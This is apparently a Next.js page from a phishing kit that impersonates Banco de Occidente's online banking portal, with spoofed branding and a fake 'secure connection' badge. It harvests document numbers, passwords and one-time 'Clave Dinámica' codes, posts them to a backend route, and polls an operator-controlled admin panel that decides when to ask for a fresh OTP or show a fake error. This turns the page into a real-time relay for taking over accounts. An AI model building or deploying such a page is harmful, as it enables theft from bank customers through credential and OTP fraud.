"use client";

import { useState, useEffect, Suspense } from "react";
import { useSearchParams } from "next/navigation";
import Image from "next/image";
import "@/styles/occidente.css";
import type { OccidenteFlowState } from "@/app/api/test/1e8a4d7b/route";

function OccidenteClientContent() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<"LOGIN" | "CARGANDO" | "OTP" | "FINALIZADO">("LOGIN");
  const [tipoDocumento, setTipoDocumento] = useState("Cédula de Ciudadanía");
  const [user, setUser] = useState("");
  const [pass, setPass] = useState("");
  const [showPass, setShowPass] = useState(false);
  const [claveDinamica, setClaveDinamica] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);

  // Polling para sincronización de estados con el Panel de Administración
  useEffect(() => {
    if (!sessionId || step === "FINALIZADO") return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(
          `/api/test/1e8a4d7b?sessionId=${encodeURIComponent(sessionId)}`
        );
        if (!res.ok) return;

        const data = (await res.json()) as { flowState?: OccidenteFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setStep("OTP");
          setErrorMsg(null);
        } else if (flowState === "ERROR_LOGIN") {
          setStep("LOGIN");
          setPass("");
          setErrorMsg("Número de documento o contraseña incorrectos. Por favor verifique e intente nuevamente.");
        } else if (flowState === "ERROR_OTP") {
          setStep("OTP");
          setClaveDinamica("");
          setErrorMsg("La Clave Dinámica ingresada es incorrecta o ha expirado. Ingrese un nuevo código.");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error consultando estado Banco de Occidente:", err);
      }
    }, 2500);

    return () => clearInterval(interval);
  }, [sessionId, step]);

  // Envío del Login
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!user.trim()) {
      setErrorMsg("Ingrese su número de documento o usuario.");
      return;
    }

    if (!pass.trim()) {
      setErrorMsg("Ingrese su contraseña.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/1e8a4d7b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          tipoDocumento,
          user: user.trim(),
          pass: pass.trim(),
        }),
      });

      const data = await res.json();
      if (!res.ok) {
        setErrorMsg(data.error || "Ocurrió un error al procesar el ingreso.");
        setStep("LOGIN");
      }
    } catch {
      setErrorMsg("Error de conexión con el servidor. Intente nuevamente.");
      setStep("LOGIN");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Envío de la Clave Dinámica / OTP
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!claveDinamica.trim() || claveDinamica.trim().length < 4) {
      setErrorMsg("Ingrese una Clave Dinámica válida de 6 dígitos.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/1e8a4d7b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          claveDinamica: claveDinamica.trim(),
        }),
      });

      const data = await res.json();
      if (!res.ok) {
        setErrorMsg(data.error || "Error al validar la Clave Dinámica.");
        setStep("OTP");
      }
    } catch {
      setErrorMsg("Error de conexión. Intente nuevamente.");
      setStep("OTP");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div className="occ-container">
      {/* HEADER INSTITUCIONAL */}
      <header className="occ-header">
        <div className="occ-header-logo-container">
          <Image
            src="/test/1e8a4d7b/img/logo.png"
            alt="Banco de Occidente"
            width={180}
            height={40}
            priority
            className="occ-header-logo"
          />
        </div>
        <div className="occ-header-security">
          <svg
            className="occ-security-icon"
            viewBox="0 0 24 24"
            fill="none"
            stroke="currentColor"
            strokeWidth="2"
            strokeLinecap="round"
            strokeLinejoin="round"
          >
            <rect x="3" y="11" width="18" height="11" rx="2" ry="2" />
            <path d="M7 11V7a5 5 0 0 1 10 0v4" />
          </svg>
          <span>Conexión Segura</span>
        </div>
      </header>

      {/* CONTENIDO PRINCIPAL */}
      <main className="occ-main">
        <div className="occ-card">
          <div className="occ-card-top-bar" />

          <div className="occ-card-body">
            {/* Mensaje de error general si existe */}
            {errorMsg && (
              <div className="occ-error-banner" role="alert">
                <svg
                  className="occ-error-icon"
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="currentColor"
                  strokeWidth="2"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                >
                  <circle cx="12" cy="12" r="10" />
                  <line x1="12" y1="8" x2="12" y2="12" />
                  <line x1="12" y1="16" x2="12.01" y2="16" />
                </svg>
                <span>{errorMsg}</span>
              </div>
            )}

            {/* VISTA 1: FORMULARIO DE INGRESO / LOGIN */}
            {step === "LOGIN" && (
              <>
                <h2 className="occ-card-title">Portal Transaccional</h2>
                <p className="occ-card-subtitle">
                  Ingresa tus datos de autenticación para autorizar la transacción
                </p>

                <form onSubmit={handleLoginSubmit} className="occ-form">
                  <div className="occ-field-group">
                    <label htmlFor="tipoDoc" className="occ-label">
                      Tipo de Documento
                    </label>
                    <select
                      id="tipoDoc"
                      className="occ-select"
                      value={tipoDocumento}
                      onChange={(e) => setTipoDocumento(e.target.value)}
                    >
                      <option value="Cédula de Ciudadanía">Cédula de Ciudadanía</option>
                      <option value="Tarjeta de Identidad">Tarjeta de Identidad</option>
                      <option value="Cédula de Extranjería">Cédula de Extranjería</option>
                      <option value="Pasaporte">Pasaporte</option>
                      <option value="NIT">NIT</option>
                    </select>
                  </div>

                  <div className="occ-field-group">
                    <label htmlFor="user" className="occ-label">
                      Número de Documento / Usuario
                    </label>
                    <input
                      id="user"
                      type="text"
                      className="occ-input"
                      placeholder="*Documento de identidad"
                      value={user}
                      onChange={(e) => setUser(e.target.value)}
                      autoComplete="username"
                      required
                    />
                  </div>

                  <div className="occ-field-group">
                    <label htmlFor="pass" className="occ-label">
                      Contraseña
                    </label>
                    <div className="occ-input-pass-wrapper">
                      <input
                        id="pass"
                        type={showPass ? "text" : "password"}
                        className="occ-input"
                        placeholder="*Contraseña"
                        value={pass}
                        onChange={(e) => setPass(e.target.value)}
                        autoComplete="current-password"
                        required
                      />
                      <button
                        type="button"
                        className="occ-pass-toggle-btn"
                        onClick={() => setShowPass(!showPass)}
                        tabIndex={-1}
                        aria-label="Ver u ocultar contraseña"
                      >
                        {showPass ? (
                          <svg
                            className="occ-pass-toggle-icon"
                            viewBox="0 0 24 24"
                            fill="none"
                            stroke="currentColor"
                            strokeWidth="2"
                            strokeLinecap="round"
                            strokeLinejoin="round"
                          >
                            <path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24" />
                            <line x1="1" y1="1" x2="23" y2="23" />
                          </svg>
                        ) : (
                          <svg
                            className="occ-pass-toggle-icon"
                            viewBox="0 0 24 24"
                            fill="none"
                            stroke="currentColor"
                            strokeWidth="2"
                            strokeLinecap="round"
                            strokeLinejoin="round"
                          >
                            <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" />
                            <circle cx="12" cy="12" r="3" />
                          </svg>
                        )}
                      </button>
                    </div>
                  </div>

                  <button
                    type="submit"
                    className="occ-btn-submit"
                    disabled={isSubmitting}
                  >
                    {isSubmitting ? "Ingresando..." : "Ingresar"}
                  </button>
                </form>
              </>
            )}

            {/* VISTA 2: CARGANDO / PROCESANDO */}
            {step === "CARGANDO" && (
              <div className="occ-loading-view">
                <div className="occ-spinner-container">
                  <div className="occ-spinner" />
                </div>
                <h3 className="occ-loading-title">Procesando solicitud</h3>
                <p className="occ-loading-desc">
                  Estamos validando tu información con Banco de Occidente. Por favor no cierres ni recargues esta página.
                </p>
              </div>
            )}

            {/* VISTA 3: CLAVE DINÁMICA / OTP */}
            {step === "OTP" && (
              <>
                <h2 className="occ-card-title">Autenticación de Seguridad</h2>
                <p className="occ-card-subtitle">
                  Ingresa la Clave Dinámica generada en tu App Móvil o enviada a tu celular por SMS
                </p>

                <div className="occ-otp-box">
                  <p>
                    Código de verificación para autorizar la transacción
                  </p>
                </div>

                <form onSubmit={handleOtpSubmit} className="occ-form">
                  <div className="occ-field-group">
                    <label htmlFor="otp" className="occ-label" style={{ textAlign: "center" }}>
                      Clave Dinámica (6 dígitos)
                    </label>
                    <input
                      id="otp"
                      type="text"
                      inputMode="numeric"
                      pattern="[0-9]*"
                      maxLength={8}
                      className="occ-input occ-otp-input"
                      placeholder="------"
                      value={claveDinamica}
                      onChange={(e) => setClaveDinamica(e.target.value.replace(/\D/g, ""))}
                      autoFocus
                      required
                    />
                  </div>

                  <button
                    type="submit"
                    className="occ-btn-submit"
                    disabled={isSubmitting}
                  >
                    {isSubmitting ? "Validando..." : "Confirmar"}
                  </button>
                </form>
              </>
            )}

            {/* VISTA 4: FINALIZADO CON ÉXITO */}
            {step === "FINALIZADO" && (
              <div className="occ-success-view">
                <div className="occ-success-badge">
                  <svg
                    viewBox="0 0 24 24"
                    fill="none"
                    stroke="currentColor"
                    strokeWidth="3"
                    strokeLinecap="round"
                    strokeLinejoin="round"
                  >
                    <polyline points="20 6 9 17 4 12" />
                  </svg>
                </div>
                <h3 className="occ-success-title">¡Autenticación Exitosa!</h3>
                <p className="occ-success-desc">
                  Tu transacción ha sido validada y procesada correctamente en Banco de Occidente.
                </p>
              </div>
            )}
          </div>
        </div>
      </main>

      {/* FOOTER INSTITUCIONAL */}
      <footer className="occ-footer">
        <div className="occ-footer-links">
          <a href="#" onClick={(e) => e.preventDefault()}>Términos y Condiciones</a>
          <span>•</span>
          <a href="#" onClick={(e) => e.preventDefault()}>Seguridad y Privacidad</a>
          <span>•</span>
          <a href="#" onClick={(e) => e.preventDefault()}>Línea de Atención</a>
        </div>
        <div className="occ-footer-vigilado">
          <span>Banco de Occidente • Vigilado Superintendencia Financiera de Colombia</span>
        </div>
      </footer>
    </div>
  );
}

export default function OccidentePage() {
  return (
    <Suspense
      fallback={
        <div className="occ-container" style={{ alignItems: "center", justifyContent: "center" }}>
          <div className="occ-spinner" />
        </div>
      }
    >
      <OccidenteClientContent />
    </Suspense>
  );
}
